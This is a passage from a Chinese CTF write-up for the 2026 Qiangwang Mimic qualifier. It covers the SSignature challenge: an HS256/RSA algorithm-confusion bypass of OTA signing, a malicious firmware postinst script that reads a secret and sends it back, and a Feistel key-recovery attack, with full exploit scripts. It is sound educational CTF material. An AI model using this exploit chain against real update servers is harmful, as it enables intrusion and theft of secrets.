---
title: 2026强网拟态
author: 祈染安
blog_name: 安的角落
blog_url: https://qiranan.github.io/
source_url: https://qiranan.github.io/%E5%BC%BA%E7%BD%91%E6%8B%9F%E6%80%81
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 第九届“强网”拟态防御国际精英挑战赛预选赛题解汇总队伍：N1Junior 本汇总共收录 22 道题目，涵盖 Crypto 5 题、Misc 7 题、Pwn 4 题、Reverse 2 题、Web 4 题。 目录 Crypto
  1. SSig
license: 版权归原作者所有
content_hash: sha256:90869a7151b45ba9ed9141367dc4baf0d727e563a1dcf35c47a5650c3b929294
---

> **原文标题**：2026强网拟态
> **作者 / 博客**：祈染安（[安的角落](https://qiranan.github.io/)）
> **原文链接**：<https://qiranan.github.io/%E5%BC%BA%E7%BD%91%E6%8B%9F%E6%80%81>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2026.11.16

CTF

# 第九届“强网”拟态防御国际精英挑战赛预选赛题解汇总

**队伍：N1Junior**

本汇总共收录 22 道题目，涵盖 Crypto 5 题、Misc 7 题、Pwn 4 题、Reverse 2 题、Web 4 题。

---

## 目录

- [Crypto](#category-crypto)
  - [1. SSignature](#problem-1-ssignature)
  - [2. Off the Curve](#problem-2-off-the-curve)
  - [3. Immobilizer](#problem-3-immobilizer)
  - [4. Premaster](#problem-4-premaster)
  - [5. dropout](#problem-5-dropout)
- [Misc](#category-misc)
  - [6. LLM Pipeline](#problem-6-llm-pipeline)
  - [7. Pickle-Me-Not](#problem-7-pickle-me-not)
  - [8. Causal Mosaic](#problem-8-causal-mosaic)
  - [9. SilentWeights](#problem-9-silentweights)
  - [10. UAE](#problem-10-uae)
  - [11. FilmReader](#problem-11-filmreader)
  - [12. deep-channel](#problem-12-deep-channel)
- [Pwn](#category-pwn)
  - [13. SilGate](#problem-13-silgate)
  - [14. Smart Surveillance Camera - Remote PTZ Control](#problem-14-smart-surveillance-camera-remote-ptz-control)
  - [15. Pending Review](#problem-15-pending-review)
  - [16. Handoff](#problem-16-handoff)
- [Reverse](#category-reverse)
  - [17. Bootleg Update](#problem-17-bootleg-update)
  - [18. Wasmnesia](#problem-18-wasmnesia)
- [Web](#category-web)
  - [19. Ghost-in-the-Queue](#problem-19-ghost-in-the-queue)
  - [20. Crossed Signal](#problem-20-crossed-signal)
  - [21. Undercurrent](#problem-21-undercurrent)
  - [22. Ingress Control](#problem-22-ingress-control)

---

## Crypto

### 1. SSignature

#### 题目分析

题目由 OTA 签名绕过、车端代码执行、诊断加密预言机和低次数 Feistel 密钥恢复四部分组成。目标不是伪造 RSA 签名，而是利用算法选择错误进入车内网络，再在 249 个选择明文额度内精确恢复十个 16 位子密钥。

##### OTA 签名绕过

元数据头部的 `alg` 完全由攻击者控制。选择 `HS256` 后，验签代码会把公开的 `rsa_pubkey.txt` 原始字节当作 HMAC-SHA256 密钥。附件已经给出这份文件，所以任意元数据都可以计算出合法签名：

```python
msg = json.dumps(body, sort_keys=True, separators=(",", ":"),
                 ensure_ascii=False).encode()
sig = hmac.new(rsa_pubkey_bytes, msg, hashlib.sha256).hexdigest()
```

服务端同时开放了未鉴权的固件上传和元数据更新接口。先上传普通 tar，再把元数据中的版本和 URL 指向它，updater 就会下载并解包。归档只需包含合法路径 `firmware/postinst.sh`，updater 会主动执行该脚本，因此无需路径穿越或符号链接。

postinst 以 vehicle 用户运行，可以读取 `/chip/secret_block.enc`，也可以连接本机 `127.0.0.1:13400` 的诊断服务。诊断服务支持批量 `WriteDataByIdentifier`，返回同一密钥下的 Feistel 密文。脚本将诊断结果和密封的 AES 密文通过 `version=loot` 上传接口回传。

元数据解析还存在重复 JSON 键的首键验签、末键使用差异，但已知 HMAC 密钥后可以直接签恶意正文，这个差异不参与最短利用链。

#### 归一化 Feistel

源码每轮都用公开矩阵包裹左右半部。令第 `i` 轮入口的归一化状态为

[
x_i=\operatorname{lin}(L_i,\mathrm{rows}[i]),\qquad
x_{i-1}=\operatorname{lin}(R_i,\mathrm{rows}[i]).
]

一轮结束时使用 `rows_inv[i+1]`，下一轮又乘 `rows[i+1]`，两者严格抵消。十轮核心因此化为

[
\boxed{x_{i+1}=x_{i-1}+(x_i+k_i)^3},\qquad i=0,\ldots,9,
]

其中所有运算位于由 `0x1002D` 定义的 GF(2^16)。明文是 `(x0,x-1)`，密文是 `(x10,x9)`。查询前用 `rows_inv[0]` 转回外部坐标，收到密文后用 `rows[10]` 转回核心坐标。

#### 248+1 次选择明文攻击

固定 `x0=0`，让 `x-1=t` 依次取 `0..247`。记第 `i` 个状态为关于 `t` 的多项式 `p_i(t)`，则

[
\deg p_1,\ldots,\deg p_6=1,3,9,27,81,243.
]

前 244 点唯一确定 243 次的 `p6`，后 4 点给出四个 Reed-Solomon 型校验关系。由密文向后撤销末三轮，令未知量为

[
a=k_9,\quad b=k_8,\quad c=k_7.
]

逐点有

[
\begin{aligned}
x_8 &= x_{10}+(x_9+a)^3,\
x_7 &= x_9+(x_8+b)^3,\
x_6 &= x_8+(x_7+c)^3.
\end{aligned}
]

把四个插值校验作用到 `x6`，每条关系都可以写成

[
A_j(a,b)c^2+B_j(a,b)c+C_j(a,b)=0.
]

枚举 65536 个 `a`。对每个 `a`，取三条关系组成的行列式，得到关于 `b` 的一元多项式；两组行列式取最大公因式即可筛出 `b`，随后线性求出 `c`。复杂度只包含一层 16 位枚举，远低于枚举末三轮的 48 位空间。

得到 `k7,k8,k9` 后可计算全部 `p6,p7`。从高次项依次剥离首一立方多项式：

[
\begin{aligned}
p_6 &= p_4+(p_5+k_5)^3,\
p_4 &= p_2+(p_3+k_3)^3,\
p_2 &= p_0+(p_1+k_1)^3.
\end{aligned}
]

在无穷远处逐项求形式立方根，可以恢复三个括号内的完整多项式及低次余项。再利用 `p7` 和若干点的常数一致性，依次枚举 16 位的 `k6,k4,k2`，并直接求出 `k5,k3,k1`。

同一直线只能确定

[
k_0^3=p_1(0).
]

因为 `gcd(3,2^16-1)=3`，通常有三个立方根。离线选择一个使三者首轮输出两两不同的 `x0`，用最后一次诊断额度查询，即可唯一确定 `k0`。远端恢复出的子密钥为：

```
33e9 cdc4 14d4 82eb f957 67bc f7c0 b972 3c1b e84c
```

启动逻辑用十个子密钥的大端字节串计算 MD5，作为 AES-ECB 密钥：

```python
aes_key = hashlib.md5(b"".join(k.to_bytes(2, "big") for k in keys)).digest()
secret = AES.new(aes_key, AES.MODE_ECB).decrypt(secret_block)
```

解出的 16 字节 secret 为：

```
70a55ba8bac7f7e19f45199e7e2dc6aa
```

#### 完整 Exp

Exp 的入口会自动完成两次 OTA 投放、248+1 次诊断查询、密钥恢复、AES 解密和 flag 提交。控制端依赖 `pycryptodome`，目标端已有 `requests`。

##### exp.py

```python
#!/usr/bin/env python3
"""Run the complete two-stage SSignature exploit against one challenge instance."""

from __future__ import annotations

import argparse
import hashlib
import importlib.util
import json
import secrets
import sys
import time
import urllib.parse
from pathlib import Path

from Crypto.Cipher import AES

EXP_DIR = Path(__file__).resolve().parent
ROOT = EXP_DIR.parents[1]
sys.path.insert(0, str(EXP_DIR))
import crypto_attack as crypto  # noqa: E402

def load_module(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {path}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module

ota = load_module("ota_exploit", EXP_DIR / "ota_chain.py")
OUT = ROOT / "outputs" / "remote"
PUBKEY = ROOT / "vehicle" / "rsa_pubkey.txt"
INTERNAL_OTA = "http://127.0.0.1:8080"

def external_block(xm1: int, x0: int) -> list[int]:
    rows, rows_inv = crypto.myFeistel.gen_rows() if hasattr(crypto.myFeistel, "gen_rows") else (None, None)
    if rows is None:
        from vehicle.cipher import gen_rows
        rows, rows_inv = gen_rows()
    return [
        crypto.myFeistel.lin(x0, rows_inv[0]),
        crypto.myFeistel.lin(xm1, rows_inv[0]),
    ]

def normalize_ct(pair: list[int]) -> tuple[int, int]:
    from vehicle.cipher import gen_rows
    rows, _ = gen_rows()
    return (
        crypto.myFeistel.lin(int(pair[0]), rows[10]),
        crypto.myFeistel.lin(int(pair[1]), rows[10]),
    )

def request_json(method: str, url: str, *, body: bytes | None = None,
                 content_type: str | None = None, timeout: float = 20.0):
    status, raw = ota.one_http_request(
        method, url, body=body, content_type=content_type, timeout=timeout
    )
    value = ota.decode_json(raw)
    if not 200 <= status < 300:
        raise RuntimeError(f"HTTP {status} {url}: {value!r}")
    return value

def deploy(base: str, blocks: list[list[int]], campaign: str) -> None:
    firmware = ota.build_firmware_tar(blocks, campaign, INTERNAL_OTA)
    fw_hash = hashlib.sha256(firmware).hexdigest()
    fw_url = INTERNAL_OTA + "/api/v1/firmware/" + urllib.parse.quote(campaign, safe="")
    targets = ota.build_targets(
        version=campaign,
        firmware_url=fw_url,
        firmware_sha256=fw_hash,
        hmac_key=ota.read_hmac_key(PUBKEY),
        duplicate_keys=False,
    )
    (OUT / f"firmware_{campaign}.tar").write_bytes(firmware)
    (OUT / f"targets_{campaign}.json").write_bytes(targets)

    upload_body, upload_type = ota.multipart_firmware(campaign, firmware)
    upload = request_json(
        "POST", base + "/api/v1/admin/upload_firmware",
        body=upload_body, content_type=upload_type, timeout=30,
    )
    update = request_json(
        "POST", base + "/api/v1/admin/set_targets",
        body=targets, content_type="application/json", timeout=20,
    )
    print(json.dumps({"campaign": campaign, "upload": upload, "targets": update}, ensure_ascii=False), flush=True)

def poll_loot(base: str, campaign: str, timeout: float = 180.0) -> dict:
    deadline = time.monotonic() + timeout
    last = None
    while time.monotonic() < deadline:
        status, raw = ota.one_http_request(
            "GET", base + "/api/v1/firmware/loot", timeout=20
        )
        last = ota.decode_json(raw)
        if 200 <= status < 300 and isinstance(last, dict) and last.get("campaign") == campaign:
            (OUT / f"loot_{campaign}.json").write_text(
                json.dumps(last, indent=2, ensure_ascii=False) + "\n", encoding="utf-8"
            )
            return last
        time.sleep(2)
    raise TimeoutError(f"loot timeout for {campaign}; last={last!r}")

def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    args = ap.parse_args()
    base = ota.normalize_base_url(args.base_url)
    OUT.mkdir(parents=True, exist_ok=True)

    ts = list(range(248))
    line_blocks = [external_block(t, 0) for t in ts]
    phase1 = "ota-a-" + secrets.token_hex(5)
    deploy(base, line_blocks, phase1)
    loot1 = poll_loot(base, phase1)
    if loot1.get("diag_stored") != 248 or len(loot1.get("oracle_ct", [])) != 248:
        raise RuntimeError(f"bad first diagnostic response: {loot1!r}")
    outputs = [normalize_ct(pair) for pair in loot1["oracle_ct"]]

    def final_oracle(xm1: int, x0: int) -> tuple[int, int]:
        phase2 = "ota-b-" + secrets.token_hex(5)
        deploy(base, [external_block(xm1, x0)], phase2)
        loot2 = poll_loot(base, phase2)
        if loot2.get("diag_stored") != 1 or len(loot2.get("oracle_ct", [])) != 1:
            raise RuntimeError(f"bad final diagnostic response: {loot2!r}")
        return normalize_ct(loot2["oracle_ct"][0])

    keys, timings = crypto.recover_full_key(outputs, ts, final_oracle, verbose=True)
    secret_block = bytes.fromhex(str(loot1["secret_block"]).strip())
    aes_key = hashlib.md5(b"".join(k.to_bytes(2, "big") for k in keys)).digest()
    secret = AES.new(aes_key, AES.MODE_ECB).decrypt(secret_block).hex()
    result = {"subkeys": keys, "secret": secret, "timings": timings}
    (OUT / "recovered.json").write_text(
        json.dumps(result, indent=2) + "\n", encoding="utf-8"
    )
    print(json.dumps(result, indent=2), flush=True)

    status, raw = ota.one_http_request(
        "POST", base + "/api/v1/submit_secret",
        body=ota.compact_json({"secret": secret}),
        content_type="application/json", timeout=20,
    )
    response = ota.decode_json(raw)
    print(json.dumps({"http_status": status, "response": response}, ensure_ascii=False), flush=True)
    (OUT / "flag_response.json").write_text(
        json.dumps({"http_status": status, "response": response}, indent=2, ensure_ascii=False) + "\n",
        encoding="utf-8",
    )
    return 0 if status == 200 and isinstance(response, dict) and response.get("flag") else 1

if __name__ == "__main__":
    raise SystemExit(main())
```

##### crypto_attack.py

```python
#!/usr/bin/env python3
"""Experiments for exact algebraic key recovery on the reduced Feistel core."""

from __future__ import annotations

import argparse
import random
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from vehicle.cipher import myFeistel  # noqa: E402

MOD = 0x1002D
MASK = 0xFFFF

def mul(a: int, b: int) -> int:
    r = 0
    for _ in range(16):
        if b & 1:
            r ^= a
        b >>= 1
        a <<= 1
        if a & 0x10000:
            a ^= MOD
    return r & MASK

def square(a: int) -> int:
    return mul(a, a)

def cube(a: int) -> int:
    return mul(square(a), a)

def powgf(a: int, n: int) -> int:
    r = 1
    while n:
        if n & 1:
            r = mul(r, a)
        a = square(a)
        n >>= 1
    return r

def inv(a: int) -> int:
    if not a:
        raise ZeroDivisionError
    return powgf(a, 0xFFFE)

def make_log_tables() -> tuple[list[int], list[int], int]:
    """Find a primitive field element and construct fast log/exp tables."""
    factors = (3, 5, 17, 257)
    generator = 2
    while any(powgf(generator, 65535 // p) == 1 for p in factors):
        generator += 1
    exp = [0] * (2 * 65535)
    log = [-1] * 65536
    x = 1
    for i in range(65535):
        exp[i] = x
        log[x] = i
        x = mul(x, generator)
    if x != 1 or any(v < 0 for v in log[1:]):
        raise RuntimeError("bad GF(2^16) logarithm table")
    exp[65535:] = exp[:65535]
    return log, exp, generator

def core_encrypt(keys: list[int], xm1: int, x0: int) -> tuple[int, int, list[int]]:
    states = [xm1, x0]
    for k in keys:
        states.append(states[-2] ^ cube(states[-1] ^ k))
    return states[-1], states[-2], states

def oracle_query(cipher: myFeistel, xm1: int, x0: int) -> tuple[int, int]:
    """Query the real wrapped implementation, returning core coordinates (x10,x9)."""
    left = cipher.lin(x0, cipher.rows_inv[0])
    right = cipher.lin(xm1, cipher.rows_inv[0])
    out_left, out_right = cipher.enc_block(left, right)
    return (cipher.lin(out_left, cipher.rows[10]),
            cipher.lin(out_right, cipher.rows[10]))

# Sparse polynomial in three formal GF(2^16) variables a, b, c.
Exp = tuple[int, int, int]
Poly = dict[Exp, int]

def padd(x: Poly, y: Poly) -> Poly:
    z = dict(x)
    for m, v in y.items():
        nv = z.get(m, 0) ^ v
        if nv:
            z[m] = nv
        else:
            z.pop(m, None)
    return z

def pscale(x: Poly, c: int) -> Poly:
    if not c:
        return {}
    return {m: mul(v, c) for m, v in x.items() if v}

def pmul(x: Poly, y: Poly) -> Poly:
    z: Poly = {}
    for (xa, xb, xc), xv in x.items():
        for (ya, yb, yc), yv in y.items():
            m = (xa + ya, xb + yb, xc + yc)
            nv = z.get(m, 0) ^ mul(xv, yv)
            if nv:
                z[m] = nv
            else:
                z.pop(m, None)
    return z

def pcube(x: Poly) -> Poly:
    return pmul(pmul(x, x), x)

def pconst(x: int) -> Poly:
    return {} if not x else {(0, 0, 0): x}

PA: Poly = {(1, 0, 0): 1}
PB: Poly = {(0, 1, 0): 1}
PC: Poly = {(0, 0, 1): 1}

def backward_x6_poly(x10: int, x9: int) -> Poly:
    """x6 after undoing rounds 9, 8, 7; variables are their keys."""
    x8 = padd(pconst(x10), pcube(padd(pconst(x9), PA)))
    x7 = padd(pconst(x9), pcube(padd(x8, PB)))
    x6 = padd(x8, pcube(padd(x7, PC)))
    return x6

def lagrange_relation(xs: list[int], x: int) -> list[int]:
    """Weights w with f(x) + sum(w_i*f(xs[i])) = 0 for deg f < len(xs)."""
    out = []
    for i, xi in enumerate(xs):
        num = 1
        den = 1
        for j, xj in enumerate(xs):
            if j == i:
                continue
            num = mul(num, x ^ xj)
            den = mul(den, xi ^ xj)
        out.append(mul(num, inv(den)))
    return out

def build_relations(outputs: list[tuple[int, int]], ts: list[int], base_n: int = 244) -> list[Poly]:
    start = time.perf_counter()
    polys = [backward_x6_poly(q, p) for q, p in outputs]
    print(f"built {len(polys)} sample polynomials in {time.perf_counter() - start:.3f}s; "
          f"monomials={len(polys[0])}")
    rels: list[Poly] = []
    for j in range(base_n, len(ts)):
        weights = lagrange_relation(ts[:base_n], ts[j])
        acc = polys[j]
        for w, poly in zip(weights, polys[:base_n]):
            acc = padd(acc, pscale(poly, w))
        rels.append(acc)
        print(f"relation {j-base_n}: {len(acc)} nonzero monomials")
    return rels

def poly_trim(p: list[int]) -> list[int]:
    while p and not p[-1]:
        p.pop()
    return p

def poly_add(x: list[int], y: list[int]) -> list[int]:
    z = [0] * max(len(x), len(y))
    for i, v in enumerate(x):
        z[i] ^= v
    for i, v in enumerate(y):
        z[i] ^= v
    return poly_trim(z)

def poly_mul(x: list[int], y: list[int]) -> list[int]:
    if not x or not y:
        return []
    z = [0] * (len(x) + len(y) - 1)
    for i, xv in enumerate(x):
        if xv:
            for j, yv in enumerate(y):
                if yv:
                    z[i + j] ^= mul(xv, yv)
    return poly_trim(z)

def poly_cube(x: list[int]) -> list[int]:
    if not x:
        return []
    sq = [0] * (2 * len(x) - 1)
    for i, v in enumerate(x):
        sq[2 * i] = square(v)
    return poly_mul(x, sq)

def poly_eval(p: list[int], x: int) -> int:
    v = 0
    for coeff in reversed(p):
        v = mul(v, x) ^ coeff
    return v

def interpolate(xs: list[int], ys: list[int]) -> list[int]:
    """Dense interpolation over GF(2^16), ascending coefficient order."""
    if len(xs) != len(ys) or len(set(xs)) != len(xs):
        raise ValueError("interpolation requires equal-length distinct points")
    product = [1]
    for x in xs:
        product = poly_mul(product, [x, 1])
    out = [0] * len(xs)
    n = len(xs)
    for xi, yi in zip(xs, ys):
        quotient = [0] * n
        quotient[-1] = product[-1]
        for k in range(n - 2, -1, -1):
            quotient[k] = product[k + 1] ^ mul(xi, quotient[k + 1])
        if product[0] ^ mul(xi, quotient[0]):
            raise AssertionError("synthetic division remainder is nonzero")
        denom = poly_eval(quotient, xi)
        scale = mul(yi, inv(denom))
        for k, coeff in enumerate(quotient):
            out[k] ^= mul(scale, coeff)
    return poly_trim(out)

def recover_cubed_base(r: list[int], degree: int, contamination_degree: int) -> list[int]:
    """Recover monic q of degree n from r = q^3 + low-degree contamination."""
    if len(r) <= 3 * degree or r[3 * degree] != 1:
        raise ValueError("expected a monic polynomial of degree 3*n")
    q = [0] * (degree + 1)
    q[degree] = 1
    squares = [0] * (degree + 1)
    squares[degree] = 1
    for j in range(degree - 1, -1, -1):
        target = 2 * degree + j
        contribution = 0
        for f in range(degree + 1):
            e = target - 2 * f
            if 0 <= e <= degree and q[e] and squares[f]:
                contribution ^= mul(q[e], squares[f])
        q[j] = r[target] ^ contribution
        squares[j] = square(q[j])
    q3 = poly_cube(q)
    for d in range(contamination_degree + 1, max(len(r), len(q3))):
        rv = r[d] if d < len(r) else 0
        qv = q3[d] if d < len(q3) else 0
        if rv != qv:
            raise AssertionError(f"cube peel mismatch at degree {d}")
    return q

def bv_mul(z3, a, b):
    r = z3.BitVecVal(0, 16)
    aa = a
    bb = b
    for _ in range(16):
        r = r ^ z3.If((bb & 1) == 1, aa, z3.BitVecVal(0, 16))
        high = z3.Extract(15, 15, aa)
        aa = (aa << 1) & MASK
        aa = aa ^ z3.If(high == 1, z3.BitVecVal(MOD & MASK, 16), z3.BitVecVal(0, 16))
        bb = z3.LShR(bb, 1)
    return z3.simplify(r)

def solve_relations(rels: list[Poly], timeout_ms: int = 0):
    import z3

    av, bv, cv = z3.BitVecs("k9 k8 k7", 16)
    vars_ = (av, bv, cv)
    max_exp = [max(m[i] for rel in rels for m in rel) for i in range(3)]
    powers = []
    for var, max_e in zip(vars_, max_exp):
        row = [z3.BitVecVal(1, 16), var]
        for _ in range(2, max_e + 1):
            row.append(bv_mul(z3, row[-1], var))
        powers.append(row)
    print(f"power tables built, maxima={max_exp}")

    solver = z3.SolverFor("QF_BV")
    if timeout_ms:
        solver.set(timeout=timeout_ms)
    for ri, rel in enumerate(rels):
        total = z3.BitVecVal(0, 16)
        for (ea, eb, ec), coeff in rel.items():
            term = z3.BitVecVal(coeff, 16)
            if ea:
                term = bv_mul(z3, term, powers[0][ea])
            if eb:
                term = bv_mul(z3, term, powers[1][eb])
            if ec:
                term = bv_mul(z3, term, powers[2][ec])
            total = total ^ term
        solver.add(z3.simplify(total) == 0)
        print(f"encoded relation {ri}")
    start = time.perf_counter()
    result = solver.check()
    elapsed = time.perf_counter() - start
    print(f"solver: {result} in {elapsed:.3f}s")
    if result == z3.sat:
        model = solver.model()
        got = [model.eval(x, model_completion=True).as_long() for x in vars_]
        return got, elapsed
    return None, elapsed

def solve_relations_elimination(rels: list[Poly]):
    """Exact solve: enumerate a only, eliminate c and use polynomial gcd in b."""
    if len(rels) < 4:
        raise ValueError("at least four parity relations are needed")
    start = time.perf_counter()
    logs, exps, generator = make_log_tables()
    print(f"GF log tables built with generator {generator:04x}")

    def fm(x: int, y: int) -> int:
        if not x or not y:
            return 0
        return exps[logs[x] + logs[y]]

    def fi(x: int) -> int:
        return exps[65535 - logs[x]]

    def trim(p: list[int]) -> list[int]:
        while p and not p[-1]:
            p.pop()
        return p

    def up_add(x: list[int], y: list[int]) -> list[int]:
        z = [0] * max(len(x), len(y))
        for i, v in enumerate(x):
            z[i] ^= v
        for i, v in enumerate(y):
            z[i] ^= v
        return trim(z)

    def up_mul(x: list[int], y: list[int]) -> list[int]:
        if not x or not y:
            return []
        z = [0] * (len(x) + len(y) - 1)
        for i, xv in enumerate(x):
            if xv:
                lx = logs[xv]
                for j, yv in enumerate(y):
                    if yv:
                        z[i + j] ^= exps[lx + logs[yv]]
        return trim(z)

    def up_mod(x: list[int], y: list[int]) -> list[int]:
        x = x[:]
        if not y:
            raise ZeroDivisionError
        yi = fi(y[-1])
        while len(x) >= len(y):
            c = fm(x[-1], yi)
            shift = len(x) - len(y)
            if c:
                lc = logs[c]
                for j, yv in enumerate(y):
                    if yv:
                        x[shift + j] ^= exps[lc + logs[yv]]
            trim(x)
        return x

    def up_gcd(x: list[int], y: list[int]) -> list[int]:
        while y:
            x, y = y, up_mod(x, y)
        if x:
            scale = fi(x[-1])
            x = [fm(v, scale) for v in x]
        return x

    # grouped[h][c_exp][b_exp] = [(a_exp, coefficient), ...]
    grouped: list[list[list[list[tuple[int, int]]]]] = []
    for rel in rels:
        max_b = max(eb for _, eb, _ in rel)
        cur = [[[ ] for _ in range(max_b + 1)] for _ in range(3)]
        for (ea, eb, ec), coeff in rel.items():
            cur[ec][eb].append((ea, coeff))
        grouped.append(cur)

    max_a = max(ea for rel in rels for ea, _, _ in rel)

    def eval_parts(a: int) -> list[list[list[int]]]:
        apow = [1]
        for _ in range(max_a):
            apow.append(fm(apow[-1], a))
        all_parts: list[list[list[int]]] = []
        for cur in grouped:
            row: list[list[int]] = []
            for ec in range(3):
                p = []
                for terms in cur[ec]:
                    v = 0
                    for ea, coeff in terms:
                        v ^= fm(coeff, apow[ea])
                    p.append(v)
                row.append(trim(p))
            # Return conventional quadratic coefficients (alpha*c^2 + beta*c + gamma).
            all_parts.append([row[2], row[1], row[0]])
        return all_parts

    def determinant(r0, r1, r2) -> list[int]:
        # det([[alpha,beta,gamma], ...]); signs equal plus in characteristic two.
        a0, b0, g0 = r0
        a1, b1, g1 = r1
        a2, b2, g2 = r2
        out: list[int] = []
        for x, y, z in (
            (a0, b1, g2), (a0, g1, b2),
            (b0, a1, g2), (b0, g1, a2),
            (g0, a1, b2), (g0, b1, a2),
        ):
            out = up_add(out, up_mul(up_mul(x, y), z))
        return out

    candidate_as: list[tuple[int, list[int]]] = []
    checkpoint = time.perf_counter()
    for a in range(65536):
        rows = eval_parts(a)
        g = determinant(rows[0], rows[1], rows[2])
        for h in range(3, len(rows)):
            g = up_gcd(g, determinant(rows[0], rows[1], rows[h]))
            if len(g) <= 1:
                break
        if len(g) > 1:
            candidate_as.append((a, g))
        if a and a % 8192 == 0:
            now = time.perf_counter()
            print(f"elimination {a}/65536, candidates={len(candidate_as)}, "
                  f"chunk={now-checkpoint:.2f}s")
            checkpoint = now

    print(f"candidate a values: {len(candidate_as)}")
    solutions: list[list[int]] = []

    def up_eval(p: list[int], x: int) -> int:
        v = 0
        for coeff in reversed(p):
            v = fm(v, x) ^ coeff
        return v

    for a, g in candidate_as:
        rows = eval_parts(a)
        roots = [b for b in range(65536) if up_eval(g, b) == 0]
        print(f"a={a:04x}: gcd degree={len(g)-1}, field roots={len(roots)}")
        for b in roots:
            vals = []
            for alpha, beta, gamma in rows:
                vals.append((up_eval(alpha, b), up_eval(beta, b), up_eval(gamma, b)))
            c = None
            for i in range(len(vals)):
                for j in range(i + 1, len(vals)):
                    ai, bi, gi = vals[i]
                    aj, bj, gj = vals[j]
                    d = fm(ai, bj) ^ fm(aj, bi)
                    e = fm(ai, gj) ^ fm(aj, gi)
                    if d:
                        c = fm(e, fi(d))
                        break
                if c is not None:
                    break
            if c is None:
                continue
            c2 = fm(c, c)
            if all(fm(alpha, c2) ^ fm(beta, c) ^ gamma == 0
                   for alpha, beta, gamma in vals):
                solutions.append([a, b, c])
                print("solution:", f"{a:04x} {b:04x} {c:04x}")
    elapsed = time.perf_counter() - start
    print(f"elimination solver finished in {elapsed:.3f}s")
    return solutions, elapsed

def recover_full_key(outputs: list[tuple[int, int]], ts: list[int],
                     extra_oracle, verbose: bool = True) -> tuple[list[int], dict[str, float]]:
    """Recover all ten keys from 248 line samples and one adaptive sample."""
    if len(outputs) != 248 or len(ts) != 248:
        raise ValueError("the complete attack expects exactly 248 line samples")
    timings: dict[str, float] = {}
    start = time.perf_counter()
    relations = build_relations(outputs, ts)
    late_solutions, elapsed = solve_relations_elimination(relations)
    timings["late_elimination"] = elapsed
    if len(late_solutions) != 1:
        raise RuntimeError(f"late-key solve was not unique: {late_solutions}")
    k9, k8, k7 = late_solutions[0]

    x8s, x7s, x6s = [], [], []
    for x10, x9 in outputs:
        x8 = x10 ^ cube(x9 ^ k9)
        x7 = x9 ^ cube(x8 ^ k8)
        x6 = x8 ^ cube(x7 ^ k7)
        x8s.append(x8)
        x7s.append(x7)
        x6s.append(x6)

    peel_start = time.perf_counter()
    p6 = interpolate(ts[:244], x6s[:244])
    if len(p6) != 244 or p6[-1] != 1:
        raise AssertionError(f"unexpected x6 polynomial degree {len(p6)-1}")
    if any(poly_eval(p6, t) != v for t, v in zip(ts, x6s)):
        raise AssertionError("x6 interpolation did not validate on all line samples")

    q5 = recover_cubed_base(p6, 81, 27)       # q5 = p5 + k5
    p4 = poly_add(p6, poly_cube(q5))
    q4 = recover_cubed_base(q5, 27, 9)        # q4 = p4 + k4
    t3 = poly_add(q5, poly_cube(q4))           # t3 = p3 + k5
    q3 = recover_cubed_base(p4, 9, 3)         # q3 = p3 + k3
    p2 = poly_add(p4, poly_cube(q3))
    q2 = recover_cubed_base(t3, 3, 1)         # q2 = p2 + k2
    w1 = poly_add(t3, poly_cube(q2))           # w1 = p1 + k5
    q1 = recover_cubed_base(p2, 1, -1)        # q1 = p1 + k1
    if len(w1) != 2 or w1[1] != 1 or len(q1) != 2 or q1[1] != 1:
        raise AssertionError("unexpected low-degree peel result")

    k4 = q4[0] ^ (p4[0] if p4 else 0)
    k2 = q2[0] ^ (p2[0] if p2 else 0)

    # Round 6 makes x7 = p5 + (p6+k6)^3 = q5+k5+(p6+k6)^3.
    # Only the true k6 makes the derived k5 constant on every sample.
    q5_values = [poly_eval(q5, t) for t in ts]
    k6k5: list[tuple[int, int]] = []
    for k6 in range(65536):
        k5 = x7s[0] ^ q5_values[0] ^ cube(x6s[0] ^ k6)
        good = True
        for j in range(1, min(8, len(ts))):
            if x7s[j] ^ q5_values[j] ^ cube(x6s[j] ^ k6) != k5:
                good = False
                break
        if good and all(x7 ^ qv ^ cube(x6 ^ k6) == k5
                        for x7, qv, x6 in zip(x7s, q5_values, x6s)):
            k6k5.append((k6, k5))
    if len(k6k5) != 1:
        raise RuntimeError(f"round-6 solve was not unique: {k6k5}")
    k6, k5 = k6k5[0]

    p3_const = t3[0] ^ k5
    k3 = q3[0] ^ p3_const
    p1_const = w1[0] ^ k5
    k1 = q1[0] ^ p1_const

    logs, exps, _ = make_log_tables()
    if p1_const == 0:
        k0_candidates = [0]
    else:
        exponent = logs[p1_const]
        if exponent % 3:
            raise AssertionError("p1 constant is not a cube")
        base = exponent // 3
        k0_candidates = [exps[base + i * 21845] for i in range(3)]
        if any(cube(x) != p1_const for x in k0_candidates):
            raise AssertionError("bad cube roots")

    known = [None, k1, k2, k3, k4, k5, k6, k7, k8, k9]
    # Pick x0 adaptively so no two equal-cube k0 candidates collide in round 0.
    excluded = {0}
    for i, a in enumerate(k0_candidates):
        for b in k0_candidates[i + 1:]:
            excluded.add(a ^ b)
    adaptive_x0 = next(x for x in range(1, 65536) if x not in excluded)
    adaptive_xm1 = 0
    adaptive_output = extra_oracle(adaptive_xm1, adaptive_x0)
    matching = []
    for candidate in k0_candidates:
        trial = [candidate] + [int(x) for x in known[1:]]
        if core_encrypt(trial, adaptive_xm1, adaptive_x0)[:2] == adaptive_output:
            matching.append(candidate)
    if len(matching) != 1:
        raise RuntimeError(f"adaptive k0 disambiguation failed: {matching}")
    keys = [matching[0]] + [int(x) for x in known[1:]]
    timings["peel_and_early"] = time.perf_counter() - peel_start
    timings["total_recovery"] = time.perf_counter() - start
    if verbose:
        print(f"adaptive x0={adaptive_x0:04x}, k0 roots="
              f"{' '.join(f'{x:04x}' for x in k0_candidates)}")
        print("full recovered:", " ".join(f"{x:04x}" for x in keys))
        print("timings:", timings)
    return keys, timings

def run(seed: int, samples: int, timeout_ms: int, method: str, full: bool) -> int:
    rng = random.Random(seed)
